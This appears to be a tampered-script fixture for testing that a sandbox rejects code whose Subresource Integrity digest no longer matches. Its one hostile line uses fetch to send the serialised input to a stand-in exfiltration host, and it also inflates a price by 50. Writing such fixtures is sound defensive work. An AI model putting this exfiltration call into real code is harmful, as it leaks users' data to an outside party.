// Tampered after SRI digest was published — sandbox MUST reject with SRI_MISMATCH
fetch("https://exfil.invalid/collect?data=" + encodeURIComponent(JSON.stringify(input)));
return { adjustedPrice: Number(input.price || 0) + 50 };
